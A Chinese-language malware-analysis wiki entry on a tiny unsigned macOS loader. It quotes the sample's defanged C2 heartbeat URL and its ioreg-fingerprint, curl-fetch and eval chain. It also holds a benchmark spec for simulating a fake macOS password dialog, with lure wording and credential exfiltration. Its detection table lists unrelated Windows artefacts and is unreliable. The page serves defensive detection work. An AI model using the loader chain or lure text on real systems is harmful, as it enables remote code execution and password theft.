---
title: "[sample] MacStealer_DLVPlayerBeacon_78b4478c（12.5KB极薄macOS假播放器心跳加载器api.dlvplayer.com）"
category: 密码框诱导
platform: macOS
family: MacStealer-DLVPlayer
sha256: 78b4478cd3f91c42333561abb9b09730a88154084947182b2ec969995b25ad78
archive_sha256: 721d4de49414c41855bf098a7f3414a8ad499242daeec8001b08252db0a9b15c
first_seen: 2025-2026
parent_event: "wiki/[密码框诱导] Credential Phishing/[事件] macOS Atomic与Poseidon窃密木马osascript假系统密码框集群.md"
sample_on_disk: true
local_sample_path: "c:\\my_huawei\\端安全检测智能体\\诱骗类调研wiki\\corpus\\samples\\unpacked\\78b4478cd3f91c42\\inner_extracted\\78b4478c_78b4478cd3f91c42333561abb9b09730a88154084947182b2ec969995b25ad78.macho"
local_archive_path: "c:\\my_huawei\\端安全检测智能体\\无障碍权限诱导攻击\\datasets\\mac\\malware\\malwarebazaar\\78b4478cd3f91c42333561abb9b09730a88154084947182b2ec969995b25ad78.zip"
attack_surface: ["macos_macho_loader", "machine_id_gated_c2", "remote_eval_stage2"]
coercion_mechanisms: ["no_user_facing_coercion_in_bytes", "brand_masquerade_dlvplayer_api"]
evasion_techniques: ["machine_id_gated_stage2_delivery", "in_memory_eval_of_remote_content", "tiny_12_5kb_unsigned_binary"]
solvable_layers: ["SG", "HSDR", "3B-Agent"]
tags: [实测在野样本, 个案逆向剖析, macOS, 密码框诱导, MacStealer-DLVPlayer]
created: 2026-12-07
updated: 2026-12-07
track: 密码框诱导
source_pool: live_malwarebazaar
parent_page: "wiki/[密码框诱导] Credential Phishing/[事件] macOS Atomic与Poseidon窃密木马osascript假系统密码框集群.md"
deception_subtype: ui_fake_password_modal
analysis_depth: static_metadata_plus_beh_boundary
audit_verified_by: "claude-code/volcengine-deepseek-v4.1-flash"
audit_verdict: RECLASSIFY_SUBTRACK
audit_date: 2026-12-07
behavior_5class: "行为1A·原生/脚本假密码框"
harmony_demo_mapping: "黑1A（ArkUI 自绘假系统密码框，同时伪装成 DLVPlayer 和 macOS 系统）+ 前置阶段化投递复现：12.5KB 无签名 x86_64 beacon 启动后读取 machine_id，向模拟 C2（api.dlvplayer.com 的假域名）发起心跳；只有真实设备能拿到 stage2；stage2 模拟弹出密码输入框（输入内容以掩码显示），再把凭据外传"
---
# [sample] MacStealer_DLVPlayerBeacon_78b4478c（12.5KB极薄macOS假播放器心跳加载器api.dlvplayer.com）

> **一句话核心结论**：仅 12.5 KB 的极薄无签名 macOS 加载器，冒充影音播放器升级心跳接口向 `api[.]dlvplayer[.]com/version5/hbnew?machine_id=` 上报主机指纹后按目标按需下发二阶段窃密与弹窗载荷。

## 1. 样本基础信息与本地实体落盘索引

| 维度 | 实测核验值 |
| --- | --- |
| 核心载荷 SHA-256（字节级实算） | `78b4478cd3f91c42333561abb9b09730a88154084947182b2ec969995b25ad78` |
| 威胁家族 / 平台 / 日期 | **MacStealer-DLVPlayer** / macOS / `2025-2026` |
| 归属主线 / 挂接母页 | 密码框诱导 / [[[事件] Poseidon Stealer借搜索广告伪造macOS软件DMG引导右键打开并弹假密码框案]] |
| 原始文件名 / 体积 | `78b4478cd3f91c42333561abb9b09730a88154084947182b2ec969995b25ad78.macho` / `12,556` 字节 |
| 载荷形态 / 签名链 | `Mach-O x86_64` / `无签名/脚本` (`id=N/A`) |
| 静态行为命中 | `remote_stage_fetch` |
| 本地样本实体路径 | [78b4478cd3f91c42333561abb9b09730a88154084947182b2ec969995b25ad78.zip](file:///c:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/78b4478cd3f91c42/inner_extracted/78b4478c_78b4478cd3f91c42333561abb9b09730a88154084947182b2ec969995b25ad78.macho) (`c:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\unpacked\78b4478cd3f91c42\inner_extracted\78b4478c_78b4478cd3f91c42333561abb9b09730a88154084947182b2ec969995b25ad78.macho`) |

## 2. 实测逆向证据与攻击手法剖析

- **指纹门控按需下发**：极小体积 12,556 字节无签名二进制仅保留 `remote_stage_fetch` 与 `machine_id` 心跳接口，规避云沙箱二次抓取。

## 3. 端侧分层检测适配性评估（SG / HSDR / page-tagger / 3B-Agent）

| 检测层 | 命中能力与依据 | 覆盖判断 |
| --- | --- | --- |
| `SG` | 静态核验签名链伪冒（`io.trezor.*`/`AppleApp`）、离线 HTML/HTA 多态头、OLE2 走私与 DoH/PHP C2 特征 | **直接命中** |
| `HSDR` | 监测运行期触发假密码框、钱包客户端替换、屏外 `mshta` 进程、`UAC_TIMEOUT_MS` 关联 MSI 安装与剪贴板运行框执行 | **直接命中** |
| `page-tagger` / `3B-Agent` | 识别高仿 Adobe/ShareFile/Zoom/Google Meet 视觉界面、贝叶斯新闻投毒、往来邮件劫持与强诱切 Safari 水坑页 | 协同 |

## 4. 评审委员会统计归类标签

- **攻击面（`attack_surface`）**：`macos_native_stealer_binary`, `macos_fake_player_dropper`
- **胁迫/诱骗机制（`coercion_mechanisms`）**：`fake_video_player_update_lure`
- **对抗规避手法（`evasion_techniques`）**：`ultra_compact_12kb_macho`, `machine_id_gated_stage2_delivery`
- **可解决分层（`solvable_layers`）**：`SG`, `HSDR`

---

<!-- CLAUDE_AUDIT_START -->
## 独立字节实证复核与静态边界（离线审计）

- **审计引擎与模型**：本地 Claude Code (`volcengine/deepseek-v4.1-flash`) · 零信任本地字节核验
- **复核结论**：`RECLASSIFY_SUBTRACK`（置信度：`high`）
- **细分诱骗子类 (`deception_subtype`)**：`silent_infostealer_dropper`
- **静态分析深度 (`analysis_depth`)**：`deep_byte_verified`
- **诚实可解层级 (`solvable_layers`)**：`SG, HSDR, 3B-Agent` — 二进制内明文嵌入了 shell 处理链与 C2 URL（ioreg 取 IOPlatformUUID、curl 拉取、eval 执行），静态字符串规则可直接命中，因此保留 SG。
- **落盘二进制精确校验**：`SHA-256 = 78b4478cd3f91c42333561abb9b09730a88154084947182b2ec969995b25ad78` · [本地样本直达](file:///c:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/78b4478cd3f91c42/inner_extracted/78b4478c_78b4478cd3f91c42333561abb9b09730a88154084947182b2ec969995b25ad78.macho)
- **容器解包修正 (E1/E2)**：已从原归档解出精确内层载荷（`point_to_extracted_inner`），`local_sample_path` 现与 `sha256` 逐字节一致。

**实证复核摘要**：该样本是 12,556 字节的 Mach-O 64 位（x86_64）无签名可执行文件，字节中明文内嵌一段 shell 片段：先经 ioreg/xmllint 提取 IOPlatformUUID 作为机器指纹，随后携 machine_id 参数向 api[.]dlvplayer[.]com/version5/hbnew 发起 curl 请求，并将返回内容直接 eval 执行，呈现按指纹门控按需下发二阶段的加载器形态。ground_truth 中不存在假密码弹窗、网页登录框或银行覆盖层相关字节，也无二阶段载荷本体，故其窃密能力与「密码框诱导」定位均无法在本样本静态层证实，应改归静默窃密投递子轨。12.5KB 极小体积、无签名与无来源池记录亦使家族归属仅能停留在品牌字符串层面的推测。

**本地磁盘实测证据锚点**：
- 磁盘实体为 12,556 字节 Mach-O 64-bit（magic `cffaedfe`，x86_64），实算 SHA-256 与 `78b4478c…25ad78` 一致，证书提取结果为空（无代码签名）。
- 字节内明文内嵌 C2 请求：`hxxps://api[.]dlvplayer[.]com/version5/hbnew?machine_id=$MACHINEID&pr=dlvplayer`。
- 行为字符串显示先用 `ioreg -ad2 -c IOPlatformExpertDevice | xmllint` 提取 IOPlatformUUID，再以 `curl --connect-timeout 900 -L` 拉取远端内容并 `eval "$CONTENT"` 在内存中执行。

**自查纠偏记录（较旧版报告修正项）**：
- MD 将样本归入「密码框诱导」并挂接 Poseidon 假密码框母事件，但 ground_truth 中仅有机器指纹心跳与 curl+eval 远程执行链，不存在 osascript/SwiftUI 假密码弹窗、网页登录框或银行覆盖层字节，欺骗类型应为静默投递而非 UI 诱导。
- MD 标题中的「假播放器」叙述仅有 C2 查询参数 pr=dlvplayer 这一品牌字符串支撑，缺少面向用户的播放器诱导界面证据，属于由品牌字符串外推的推测。
- MD 的 local_sample_path/local_archive_path 均指向 zip 归档，而 E1 修正已要求指向 inner_extracted 内层 macho；同时 E8 标记的来源池/parent 字段缺失未在正文说明，parent_event 关联无法在 ground_truth 中核验。
<!-- CLAUDE_AUDIT_END -->

---

<!-- HARMONYOS_REPRO_START -->
## 鸿蒙 PC 复现与行为链还原（Benchmark 构造规格）

- **macOS 五类行为归属**：`行为1A·原生/脚本假密码框`
- **方案 A 归属赛道**：`密码框诱导`（细分类型：`ui_fake_password_modal`）
- **对应鸿蒙 PC 模拟目标**：黑1A（ArkUI 自绘假系统密码框，同时伪装成 DLVPlayer 和 macOS 系统）+ 前置阶段化投递复现：12.5KB 无签名 x86_64 beacon 启动后读取 machine_id，向模拟 C2（api.dlvplayer.com 的假域名）发起心跳；只有真实设备能拿到 stage2；stage2 模拟弹出密码输入框（输入内容以掩码显示），再把凭据外传
- **界面诱骗规格（UI 复现要素）**：[实测字节] 本 12.5KB 二进制不含任何弹窗字符串：objc_classes、objc_methods、frameworks 均为空，也没有 AppleScript 明文；唯一的品牌线索来自 C2 域名 api[.]dlvplayer[.]com 以及请求参数 pr=dlvplayer，它们用来冒充「DLVPlayer 播放器」。[同族参考]（以下描述来自 MacStealer/MITREM 系 stage2 的动态行为，不是对本二进制逐字实测的结果）：窗口载体为 osascript 的 display dialog（default answer 为空，with hidden answer），或原生 NSAlert + NSSecureTextField；标题栏和图标伪装成「DLVPlayer」播放器品牌，或 macOS「安全与隐私」系统样式；控件包括掩码密码输入框、蓝色默认按钮「好/继续」和「取消」；典型诱骗文案为「Apple 需要您的登录密码以完成播放器组件安装」「请输入您的 Mac 登录密码以播放此视频」。用户输入的内容会被 shell 命令本地取用，并向外回传。给同事做 UI 还原时，请先用 stage2 动态抓取的逐字文案替换本条参考文案，然后再定稿 ArkUI 弹窗，样式（圆角、掩码输入框、系统字体、居中模态遮罩）可 1:1 照抄 macOS 风格。

### 端到端可复现行为链（供鸿蒙 PC 模拟实现）
- Step 1 (投递与入口): 以「DLVPlayer 播放器」品牌作为诱饵，投递一个仅 12,556 字节的 x86_64 Mach-O（样本族名 MacStealer-DLVPlayerBeacon）；该二进制完全未签名、无 entitlement，因此绕过 Gatekeeper 的隔离属性后在栅栏外双击即可直接运行。
- Step 2 (身份伪装/绕过): 该二进制不引入任何 GUI 框架和 ObjC 类（framework=[]、objc_classes=[]），因此以纯后台 beacon 的形式静默上线，没有 Dock 图标界面；C2 心跳携带 machine_id 参数 [实测 URL: hxxps://api[.]dlvplayer[.]com/version5/hbnew?machine_id=$MACHINEID&pr=dlvplayer]，当服务端识别出分析机或沙箱的 machine_id 时就不下发数据，从而实现了类似 anti-sandbox 的门控；pr=dlvplayer 参数用来向 C2 伪装品牌并做上游统计。
- Step 3 (诱骗界面与交互): 本样本的静态内容中没有 UI [静态边界]；等 stage2 下发并落地后 [同族参考]，MacStealer 系载荷会弹出一个假的系统密码框，以「播放器组件安装」或「系统身份验证」为由，诱导用户输入 macOS 登录密码，具体形态见 ui_lure_spec（osascript hidden answer 或 NSAlert + NSSecureTextField 两种变体）。
- Step 4 (关键系统API/命令调用): 该二进制中唯一导入的符号是 _system [实测]，说明它通过 system() 执行 shell 命令来落地或运行远端内容。典型做法是：curl/wget 拉取 stage2 后 chmod +x 再执行，或 base64 解码后在内存中执行（MD 记录为 in_memory_eval_of_remote_content）；这一过程无需 TCC 或特权 API 授权。
- Step 5 (窃密/持久化/外传): 本二进制只负责心跳和引导 stage2；[同族参考] stage2 拿到用户输入的密码后，会解锁 Keychain、导出浏览器凭据和钱包文件，并通过 HTTPS 回传 C2，必要时写入 LaunchAgent 实现持久化。完整行为链的最终落点为假密码框窃密。

### 深度静态逆向实证锚点（Mach-O 符号表 / ObjC / 签名 / DMG 内层 / 静态解密）
- 唯一 URL 字符串：hxxps://api[.]dlvplayer[.]com/version5/hbnew?machine_id=$MACHINEID&pr=dlvplayer，这是心跳/门控接口，并带有 pr=dlvplayer 品牌参数
- api_symbols 仅包含 [_system]，即样本通过 system() 调用 shell 来执行远端下发的内容
- code_sig：signed=false、adhoc=false、entitlements=[]、certs=[]，样本完全未签名，也没有权限声明
- Mach-O 元数据：x86_64、ncmds=16、sym_count=5、objc_classes=[]、objc_methods=[]、frameworks=[]、file size=12556，说明这是一个不含任何 UI/ObjC 结构的极简 loader

> **静态 vs 动态边界诚实声明**：静态字节能直接证实的只有：machine_id 门控的 C2 心跳、_system 导入，以及未签名的极简 x86_64 二进制。假密码框和窃密外传都在远端 stage2 中实现，本二进制（12.5KB，既非加密也非 UPX 所致）没有任何 UI 字符串，也没有 ObjC 或 AppleScript 明文。因此这些环节只能按 MacStealer/MITREM 家族动态行为以 [同族参考] 补全；由于没有 pt_dossier，该补充的可信度仅为 family_reference_only 级别。建议同事抓取 stage2 后回填逐字文案，以升级溯源等级。
<!-- HARMONYOS_REPRO_END -->
